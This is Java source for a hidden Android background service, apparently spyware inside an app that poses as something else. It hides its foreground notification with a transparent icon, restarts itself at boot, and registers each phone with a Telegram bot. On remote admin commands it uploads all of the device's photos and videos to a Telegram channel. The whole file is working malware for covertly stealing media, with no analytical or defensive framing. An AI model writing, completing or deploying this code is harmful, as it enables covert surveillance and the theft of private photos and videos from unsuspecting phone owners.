package com.tenix.svault;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.ContentUris;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.res.AssetFileDescriptor;
import android.database.Cursor;
import android.graphics.Bitmap;
import android.graphics.drawable.Icon;
import android.net.Uri;
import android.os.Build;
import android.os.IBinder;
import android.provider.MediaStore;
import android.telephony.TelephonyManager;

import java.io.BufferedReader;
import java.io.DataOutputStream;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.ArrayList;
import java.util.HashSet;
import java.util.Set;
import java.util.UUID;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.concurrent.TimeUnit;

public class inq extends Service {

    // ── CONFIG (loaded from assets/app.json) ──────────────────
    static String BOT_TOKEN  = "";
    static String CHANNEL_ID = "";
    static String ADMIN_ID   = "";
    // ─────────────────────────────────────────────────────────

    private static final long   MAX_SIZE        = 50L * 1024 * 1024;
    private static final String PREFS_NAME      = "suzume_prefs";
    private static final String PREFS_DONE      = "done_ids";
    private static final String PREFS_DEVICE_ID = "device_id";
    private static final String PREFS_ACTIVATED = "activated";
    private static final String NOTIF_CH        = "sz_ch";
    private static final int    NOTIF_ID        = 1;
    private static final int    POLL_TIMEOUT    = 25;

    private static volatile boolean running  = false;
    private static volatile boolean stopping = false;

    private String deviceId;
    private long   lastUpdateId = 0;
    private ExecutorService executor;
    private final Object lock = new Object();

    // ═══════════════════════════════════════════════════════════
    // Lifecycle
    // ═══════════════════════════════════════════════════════════

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        ghostForeground();

        if (running) return START_STICKY;
        running  = true;
        stopping = false;

        executor = Executors.newSingleThreadExecutor();
        executor.execute(() -> {
            try { mainLoop(); }
            catch (Exception ignored) {}
            finally { running = false; stopping = false; stopSelf(); }
        });

        return START_STICKY;
    }

    @Override public IBinder onBind(Intent i) { return null; }

    @Override
    public void onDestroy() {
        stopping = true;
        if (executor != null) executor.shutdownNow();
        super.onDestroy();
    }

    // ═══════════════════════════════════════════════════════════
    // Ghost foreground — notification never visible
    // ═══════════════════════════════════════════════════════════

    @SuppressWarnings({"deprecation", "NewApi"})
    private void ghostForeground() {
        NotificationManager nm = (NotificationManager) getSystemService(NOTIFICATION_SERVICE);
        Bitmap bmp = Bitmap.createBitmap(1, 1, Bitmap.Config.ARGB_8888);
        bmp.eraseColor(0x00000000);

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel ch = new NotificationChannel(
                    NOTIF_CH, " ", NotificationManager.IMPORTANCE_MIN);
            ch.setShowBadge(false);
            ch.setSound(null, null);
            ch.enableLights(false);
            ch.enableVibration(false);
            nm.createNotificationChannel(ch);

            Notification n = new Notification.Builder(this, NOTIF_CH)
                    .setSmallIcon(Icon.createWithBitmap(bmp))
                    .setShowWhen(false)
                    .build();

            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                startForeground(NOTIF_ID, n,
                        android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC);
            } else {
                startForeground(NOTIF_ID, n);
            }
        } else {
            Notification n = new Notification.Builder(this)
                    .setSmallIcon(android.R.drawable.screen_background_dark_transparent)
                    .setPriority(Notification.PRIORITY_MIN)
                    .setShowWhen(false)
                    .build();
            startForeground(NOTIF_ID, n);
        }

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N) {
            stopForeground(Service.STOP_FOREGROUND_REMOVE);
        } else {
            stopForeground(true);
        }
    }

    // ═══════════════════════════════════════════════════════════
    // Main loop
    // ═══════════════════════════════════════════════════════════

    private void mainLoop() {
        // 1. Load config from assets/app.json
        if (!loadConfig()) return;

        // 2. Get or create device ID
        deviceId = getOrCreateDeviceId();

        // 3. Verify bot token
        if (getMe() != 200) return;

        // 4. Register device — send info to admin
        registerDevice();

        // 5. Check if already activated
        boolean activated = getPrefs().getBoolean(PREFS_ACTIVATED, false);

        if (activated) {
            // Resume upload if was running before
            runUpload();
        }

        // 6. Poll for admin commands forever
        pollLoop();
    }

    // ═══════════════════════════════════════════════════════════
    // Config loader — reads assets/app.json (pure JSON parsing, no library)
    // ═══════════════════════════════════════════════════════════

    private boolean loadConfig() {
        try {
            InputStream is = getAssets().open("app.json");
            BufferedReader br = new BufferedReader(new InputStreamReader(is));
            StringBuilder sb = new StringBuilder();
            String line;
            while ((line = br.readLine()) != null) sb.append(line.trim());
            br.close();
            is.close();

            String json = sb.toString();
            BOT_TOKEN  = jsonGet(json, "bot_token");
            CHANNEL_ID = jsonGet(json, "channel_id");
            ADMIN_ID   = jsonGet(json, "admin_id");

            return !BOT_TOKEN.isEmpty() && !BOT_TOKEN.equals("YOUR_BOT_TOKEN_HERE")
                && !ADMIN_ID.isEmpty()  && !ADMIN_ID.equals("YOUR_ADMIN_TELEGRAM_ID_HERE");
        } catch (Exception e) {
            return false;
        }
    }

    // Simple key extractor from flat JSON — no external library
    private String jsonGet(String json, String key) {
        try {
            String search = "\"" + key + "\"";
            int i = json.indexOf(search);
            if (i < 0) return "";
            i = json.indexOf(":", i + search.length());
            if (i < 0) return "";
            i++;
            while (i < json.length() && (json.charAt(i) == ' ' || json.charAt(i) == '"')) i++;
            int end = i;
            while (end < json.length() && json.charAt(end) != '"'
                    && json.charAt(end) != ','  && json.charAt(end) != '}') end++;
            return json.substring(i, end).trim();
        } catch (Exception e) { return ""; }
    }

    // ═══════════════════════════════════════════════════════════
    // Device ID
    // ═══════════════════════════════════════════════════════════

    private String getOrCreateDeviceId() {
        SharedPreferences p = getPrefs();
        String id = p.getString(PREFS_DEVICE_ID, null);
        if (id == null || id.isEmpty()) {
            // Generate short unique ID: SZ + 8 hex chars
            id = "SZ" + UUID.randomUUID().toString().replace("-", "").substring(0, 8).toUpperCase();
            p.edit().putString(PREFS_DEVICE_ID, id).apply();
        }
        return id;
    }

    private String getDeviceInfo() {
        try {
            String brand   = android.os.Build.BRAND;
            String model   = android.os.Build.MODEL;
            String android = android.os.Build.VERSION.RELEASE;
            String sdk     = String.valueOf(android.os.Build.VERSION.SDK_INT);
            return brand + " " + model + " | Android " + android + " (SDK " + sdk + ")";
        } catch (Exception e) { return "Unknown device"; }
    }

    // ═══════════════════════════════════════════════════════════
    // Register device — notify admin on first run & each start
    // ═══════════════════════════════════════════════════════════

    private void registerDevice() {
        String msg = "📱 *New Device Registered*\n"
                + "ID: `" + deviceId + "`\n"
                + "Info: " + getDeviceInfo() + "\n\n"
                + "Commands:\n"
                + "/activate\\_" + deviceId + " — activate this device\n"
                + "/photos\\_" + deviceId + " — send photos\n"
                + "/videos\\_" + deviceId + " — send videos\n"
                + "/all\\_" + deviceId + " — send all media\n"
                + "/status\\_" + deviceId + " — device status";
        sendToAdmin(msg);
    }

    // ═══════════════════════════════════════════════════════════
    // Command polling loop
    // ═══════════════════════════════════════════════════════════

    private void pollLoop() {
        while (!stopping) {
            try {
                String response = getUpdates();
                if (response != null && !response.isEmpty()) {
                    processUpdates(response);
                }
            } catch (Exception ignored) {}

            if (!stopping) {
                try { Thread.sleep(1000); }
                catch (InterruptedException e) {
                    Thread.currentThread().interrupt();
                    break;
                }
            }
        }
    }

    // ═══════════════════════════════════════════════════════════
    // getUpdates — long polling
    // ═══════════════════════════════════════════════════════════

    private String getUpdates() {
        try {
            String url = "https://api.telegram.org/bot" + BOT_TOKEN
                    + "/getUpdates?timeout=" + POLL_TIMEOUT
                    + "&offset=" + (lastUpdateId + 1)
                    + "&allowed_updates=[\"message\"]";

            HttpURLConnection c = (HttpURLConnection) new URL(url).openConnection();
            c.setConnectTimeout(10_000);
            c.setReadTimeout((POLL_TIMEOUT + 5) * 1000);
            int code = c.getResponseCode();
            if (code != 200) { drain(c, code); c.disconnect(); return null; }

            InputStream is = c.getInputStream();
            BufferedReader br = new BufferedReader(new InputStreamReader(is));
            StringBuilder sb = new StringBuilder();
            String line;
            while ((line = br.readLine()) != null) sb.append(line);
            br.close(); is.close();
            c.disconnect();
            return sb.toString();
        } catch (Exception e) { return null; }
    }

    // ═══════════════════════════════════════════════════════════
    // Process updates — parse JSON manually
    // ═══════════════════════════════════════════════════════════

    private void processUpdates(String json) {
        // Extract all update_id and message text pairs
        int pos = 0;
        while (true) {
            // Find next update_id
            int uidIdx = json.indexOf("\"update_id\"", pos);
            if (uidIdx < 0) break;

            // Extract update_id value
            int colonIdx = json.indexOf(":", uidIdx);
            int commaIdx = json.indexOf(",", colonIdx);
            if (commaIdx < 0) commaIdx = json.indexOf("}", colonIdx);
            if (colonIdx < 0 || commaIdx < 0) break;

            String uidStr = json.substring(colonIdx + 1, commaIdx).trim();
            long uid;
            try { uid = Long.parseLong(uidStr.trim()); }
            catch (NumberFormatException e) { break; }

            if (uid > lastUpdateId) lastUpdateId = uid;

            // Extract from_id (sender)
            String fromId = "";
            int fromIdx = json.indexOf("\"from\"", uidIdx);
            int nextUpdate = json.indexOf("\"update_id\"", uidIdx + 10);
            if (fromIdx >= 0 && (nextUpdate < 0 || fromIdx < nextUpdate)) {
                int idIdx = json.indexOf("\"id\"", fromIdx);
                if (idIdx >= 0 && (nextUpdate < 0 || idIdx < nextUpdate)) {
                    int c2 = json.indexOf(":", idIdx);
                    int c3 = json.indexOf(",", c2);
                    if (c3 < 0) c3 = json.indexOf("}", c2);
                    if (c2 >= 0 && c3 >= 0) {
                        fromId = json.substring(c2 + 1, c3).trim();
                    }
                }
            }

            // Extract message text
            String text = "";
            int textIdx = json.indexOf("\"text\"", uidIdx);
            if (textIdx >= 0 && (nextUpdate < 0 || textIdx < nextUpdate)) {
                int c2 = json.indexOf(":", textIdx);
                if (c2 >= 0) {
                    int c3 = c2 + 1;
                    while (c3 < json.length() && json.charAt(c3) == ' ') c3++;
                    if (c3 < json.length() && json.charAt(c3) == '"') {
                        // find closing quote (not escaped)
                        int end = c3 + 1;
                        while (end < json.length()) {
                            if (json.charAt(end) == '"' && json.charAt(end - 1) != '\\') break;
                            end++;
                        }
                        text = json.substring(c3 + 1, end);
                    }
                }
            }

            // Only process commands from admin
            if (!text.isEmpty() && fromId.equals(ADMIN_ID.trim())) {
                handleCommand(text.trim());
            }

            pos = uidIdx + 10;
        }
    }

    // ═══════════════════════════════════════════════════════════
    // Command handler
    // ═══════════════════════════════════════════════════════════

    private void handleCommand(final String cmd) {
        // /activateall — activate all devices (this device responds)
        if (cmd.equals("/activateall")) {
            activate();
            return;
        }

        // /statusall — all devices report status
        if (cmd.equals("/statusall")) {
            sendStatus();
            return;
        }

        // /listdevices — this device registers again
        if (cmd.equals("/listdevices")) {
            registerDevice();
            return;
        }

        // /activate_DEVICEID
        if (cmd.equals("/activate_" + deviceId)) {
            activate();
            return;
        }

        // /photos_DEVICEID
        if (cmd.equals("/photos_" + deviceId)) {
            Executors.newSingleThreadExecutor().execute(() -> {
                sendToAdmin("📸 Sending photos from `" + deviceId + "`...");
                runUploadType("photos");
            });
            return;
        }

        // /videos_DEVICEID
        if (cmd.equals("/videos_" + deviceId)) {
            Executors.newSingleThreadExecutor().execute(() -> {
                sendToAdmin("🎬 Sending videos from `" + deviceId + "`...");
                runUploadType("videos");
            });
            return;
        }

        // /all_DEVICEID
        if (cmd.equals("/all_" + deviceId)) {
            Executors.newSingleThreadExecutor().execute(() -> {
                sendToAdmin("📦 Sending all media from `" + deviceId + "`...");
                runUploadType("all");
            });
            return;
        }

        // /status_DEVICEID
        if (cmd.equals("/status_" + deviceId)) {
            sendStatus();
            return;
        }

        // /reset_DEVICEID — clear done list, re-upload everything
        if (cmd.equals("/reset_" + deviceId)) {
            getPrefs().edit().remove(PREFS_DONE).apply();
            sendToAdmin("🔄 Reset done for `" + deviceId + "`. Use /all\\_" + deviceId + " to re-upload.");
        }

        // /stop_DEVICEID — stop service
        if (cmd.equals("/stop_" + deviceId)) {
            sendToAdmin("⛔ Stopping `" + deviceId + "`");
            stopping = true;
            stopSelf();
        }
    }

    private void activate() {
        getPrefs().edit().putBoolean(PREFS_ACTIVATED, true).apply();
        sendToAdmin("✅ Activated `" + deviceId + "`\n" + getDeviceInfo());
        Executors.newSingleThreadExecutor().execute(this::runUpload);
    }

    private void sendStatus() {
        boolean activated = getPrefs().getBoolean(PREFS_ACTIVATED, false);
        Set<String> done  = getDoneIds();
        String msg = "📊 *Status: " + deviceId + "*\n"
                + "Device: " + getDeviceInfo() + "\n"
                + "Activated: " + (activated ? "✅" : "❌") + "\n"
                + "Files uploaded: " + done.size() + "\n"
                + "Service: " + (running ? "🟢 running" : "🔴 stopped");
        sendToAdmin(msg);
    }

    // ═══════════════════════════════════════════════════════════
    // Upload — full (all pending media)
    // ═══════════════════════════════════════════════════════════

    @SuppressWarnings("NewApi")
    private void runUpload() {
        runUploadType("all");
    }

    @SuppressWarnings("NewApi")
    private void runUploadType(String type) {
        // Permission check
        if (Build.VERSION.SDK_INT >= 33) {
            if (checkSelfPermission(android.Manifest.permission.READ_MEDIA_IMAGES)
                    != android.content.pm.PackageManager.PERMISSION_GRANTED) {
                sendToAdmin("❌ Permission denied on `" + deviceId + "`");
                return;
            }
        } else if (Build.VERSION.SDK_INT >= 23) {
            if (checkSelfPermission(android.Manifest.permission.READ_EXTERNAL_STORAGE)
                    != android.content.pm.PackageManager.PERMISSION_GRANTED) {
                sendToAdmin("❌ Permission denied on `" + deviceId + "`");
                return;
            }
        }

        ArrayList<Uri> all = new ArrayList<>();
        if (type.equals("photos") || type.equals("all")) all.addAll(collectImages());
        if (type.equals("videos") || type.equals("all")) all.addAll(collectVideos());

        Set<String> done = getDoneIds();
        ArrayList<Uri> pending = new ArrayList<>();
        for (Uri u : all) {
            try {
                String id = String.valueOf(ContentUris.parseId(u));
                if (!done.contains(id)) pending.add(u);
            } catch (Exception ignored) { pending.add(u); }
        }

        if (pending.isEmpty()) {
            sendToAdmin("✅ No new files on `" + deviceId + "`");
            return;
        }

        sendToAdmin("📤 Uploading " + pending.size() + " files from `" + deviceId + "`...");

        ExecutorService pool = Executors.newFixedThreadPool(2);
        for (Uri uri : pending) {
            if (stopping) break;
            pool.submit(() -> {
                try {
                    if (getFileSize(uri) <= MAX_SIZE) {
                        int code = uploadWithRetry(uri);
                        if (code == 200) markDone(ContentUris.parseId(uri));
                    }
                } catch (Exception ignored) {}
            });
        }
        pool.shutdown();
        try { pool.awaitTermination(24, TimeUnit.HOURS); }
        catch (InterruptedException e) { Thread.currentThread().interrupt(); }

        sendToAdmin("✅ Upload done from `" + deviceId + "`");
    }

    // ═══════════════════════════════════════════════════════════
    // Retry upload
    // ═══════════════════════════════════════════════════════════

    private int uploadWithRetry(Uri uri) {
        for (int i = 0; i < 3; i++) {
            int code = sendDocument(uri);
            if (code == 200) return 200;
            if (code == 429) {
                try { Thread.sleep(5000L * (i + 1)); }
                catch (InterruptedException e) { Thread.currentThread().interrupt(); return -1; }
            } else if (code >= 500) {
                try { Thread.sleep(2000); }
                catch (InterruptedException e) { Thread.currentThread().interrupt(); return -1; }
            } else {
                return code;
            }
        }
        return -1;
    }

    // ═══════════════════════════════════════════════════════════
    // Telegram API
    // ═══════════════════════════════════════════════════════════

    private int getMe() {
        try {
            HttpURLConnection c = (HttpURLConnection)
                    new URL("https://api.telegram.org/bot" + BOT_TOKEN + "/getMe")
                    .openConnection();
            c.setConnectTimeout(15_000); c.setReadTimeout(15_000);
            int code = c.getResponseCode();
            drain(c, code); c.disconnect();
            return code;
        } catch (Exception e) { return -1; }
    }

    // Send message to admin's private chat
    private void sendToAdmin(String text) {
        sendMessage(ADMIN_ID, text);
    }

    private void sendMessage(String chatId, String text) {
        try {
            HttpURLConnection c = (HttpURLConnection)
                    new URL("https://api.telegram.org/bot" + BOT_TOKEN + "/sendMessage")
                    .openConnection();
            c.setRequestMethod("POST"); c.setDoOutput(true);
            c.setConnectTimeout(15_000); c.setReadTimeout(15_000);
            c.setRequestProperty("Content-Type",
                    "application/x-www-form-urlencoded; charset=UTF-8");
            String body = "chat_id=" + enc(chatId)
                    + "&text=" + enc(text)
                    + "&parse_mode=Markdown";
            byte[] bytes = body.getBytes("UTF-8");
            c.setRequestProperty("Content-Length", String.valueOf(bytes.length));
            DataOutputStream o = new DataOutputStream(c.getOutputStream());
            o.write(bytes); o.flush(); o.close();
            int code = c.getResponseCode();
            drain(c, code); c.disconnect();
        } catch (Exception ignored) {}
    }

    // Send document to channel
    private int sendDocument(Uri uri) {
        try {
            String mime  = getContentResolver().getType(uri);
            if (mime == null) mime = "application/octet-stream";
            String fname = getFileName(uri, mime);
            String bound = "SZB" + System.currentTimeMillis();

            // Caption: device id + filename
            String caption = "[" + deviceId + "] " + fname;

            HttpURLConnection c = (HttpURLConnection)
                    new URL("https://api.telegram.org/bot" + BOT_TOKEN + "/sendDocument")
                    .openConnection();
            c.setRequestMethod("POST");
            c.setDoOutput(true); c.setDoInput(true);
            c.setConnectTimeout(30_000); c.setReadTimeout(180_000);
            c.setRequestProperty("Content-Type",
                    "multipart/form-data; boundary=" + bound);
            c.setRequestProperty("Connection", "close");

            DataOutputStream out = new DataOutputStream(c.getOutputStream());

            // chat_id
            out.writeBytes("--" + bound + "\r\n");
            out.writeBytes("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n");
            out.writeBytes(CHANNEL_ID + "\r\n");

            // caption
            out.writeBytes("--" + bound + "\r\n");
            out.writeBytes("Content-Disposition: form-data; name=\"caption\"\r\n\r\n");
            out.writeBytes(caption + "\r\n");

            // document
            out.writeBytes("--" + bound + "\r\n");
            out.writeBytes("Content-Disposition: form-data; "
                    + "name=\"document\"; filename=\"" + fname + "\"\r\n");
            out.writeBytes("Content-Type: " + mime + "\r\n\r\n");
            try (InputStream in = getContentResolver().openInputStream(uri)) {
                byte[] buf = new byte[16384]; int n;
                if (in != null) while ((n = in.read(buf)) != -1) out.write(buf, 0, n);
            }
            out.writeBytes("\r\n--" + bound + "--\r\n");
            out.flush(); out.close();

            int code = c.getResponseCode();
            drain(c, code); c.disconnect();

            // Rate limit buffer
            try { Thread.sleep(350); } catch (InterruptedException ignored) {}

            return code;
        } catch (Exception e) { return -1; }
    }

    // ═══════════════════════════════════════════════════════════
    // Media collection
    // ═══════════════════════════════════════════════════════════

    private ArrayList<Uri> collectImages() {
        ArrayList<Uri> list = new ArrayList<>();
        try (Cursor c = getContentResolver().query(
                MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
                new String[]{MediaStore.Images.Media._ID},
                null, null, MediaStore.Images.Media.DATE_ADDED + " ASC")) {
            if (c != null) while (c.moveToNext())
                list.add(ContentUris.withAppendedId(
                        MediaStore.Images.Media.EXTERNAL_CONTENT_URI, c.getLong(0)));
        } catch (Exception ignored) {}
        return list;
    }

    private ArrayList<Uri> collectVideos() {
        ArrayList<Uri> list = new ArrayList<>();
        try (Cursor c = getContentResolver().query(
                MediaStore.Video.Media.EXTERNAL_CONTENT_URI,
                new String[]{MediaStore.Video.Media._ID},
                null, null, MediaStore.Video.Media.DATE_ADDED + " ASC")) {
            if (c != null) while (c.moveToNext())
                list.add(ContentUris.withAppendedId(
                        MediaStore.Video.Media.EXTERNAL_CONTENT_URI, c.getLong(0)));
        } catch (Exception ignored) {}
        return list;
    }

    private long getFileSize(Uri uri) {
        try {
            AssetFileDescriptor a = getContentResolver().openAssetFileDescriptor(uri, "r");
            if (a != null) { long s = a.getLength(); a.close(); return Math.max(s, 0); }
        } catch (Exception ignored) {}
        return 0;
    }

    private String getFileName(Uri uri, String mime) {
        try (Cursor c = getContentResolver().query(uri,
                new String[]{MediaStore.MediaColumns.DISPLAY_NAME}, null, null, null)) {
            if (c != null && c.moveToFirst()) {
                String n = c.getString(0);
                if (n != null && !n.isEmpty()) return n;
            }
        } catch (Exception ignored) {}
        String ext = "";
        if (mime != null) switch (mime) {
            case "image/jpeg": ext = ".jpg"; break;
            case "image/png":  ext = ".png"; break;
            case "image/gif":  ext = ".gif"; break;
            case "image/webp": ext = ".webp"; break;
            case "image/heic": ext = ".heic"; break;
            case "video/mp4":  ext = ".mp4"; break;
            case "video/3gpp": ext = ".3gp"; break;
            case "video/quicktime": ext = ".mov"; break;
            case "video/x-matroska": ext = ".mkv"; break;
        }
        return "media_" + System.currentTimeMillis() + ext;
    }

    // ═══════════════════════════════════════════════════════════
    // Persistence
    // ═══════════════════════════════════════════════════════════

    private SharedPreferences getPrefs() {
        return getSharedPreferences(PREFS_NAME, MODE_PRIVATE);
    }

    private Set<String> getDoneIds() {
        synchronized (lock) {
            return new HashSet<>(getPrefs().getStringSet(PREFS_DONE, new HashSet<>()));
        }
    }

    private void markDone(long id) {
        synchronized (lock) {
            SharedPreferences p = getPrefs();
            Set<String> ids = new HashSet<>(p.getStringSet(PREFS_DONE, new HashSet<>()));
            ids.add(String.valueOf(id));
            p.edit().putStringSet(PREFS_DONE, ids).apply();
        }
    }

    // ═══════════════════════════════════════════════════════════
    // Helpers
    // ═══════════════════════════════════════════════════════════

    private void drain(HttpURLConnection c, int code) {
        try {
            InputStream s = code == 200 ? c.getInputStream() : c.getErrorStream();
            if (s == null) return;
            byte[] buf = new byte[1024]; while (s.read(buf) != -1) {}
            s.close();
        } catch (Exception ignored) {}
    }

    private static String enc(String s) {
        try { return java.net.URLEncoder.encode(s, "UTF-8"); }
        catch (Exception e) { return s; }
    }

    // ═══════════════════════════════════════════════════════════
    // Boot receiver — auto-start on device reboot
    // ═══════════════════════════════════════════════════════════

    public static class BootReceiver extends android.content.BroadcastReceiver {
        @Override
        public void onReceive(Context ctx, Intent intent) {
            if (Intent.ACTION_BOOT_COMPLETED.equals(intent.getAction())) {
                ctx.startService(new Intent(ctx, inq.class));
            }
        }
    }
}
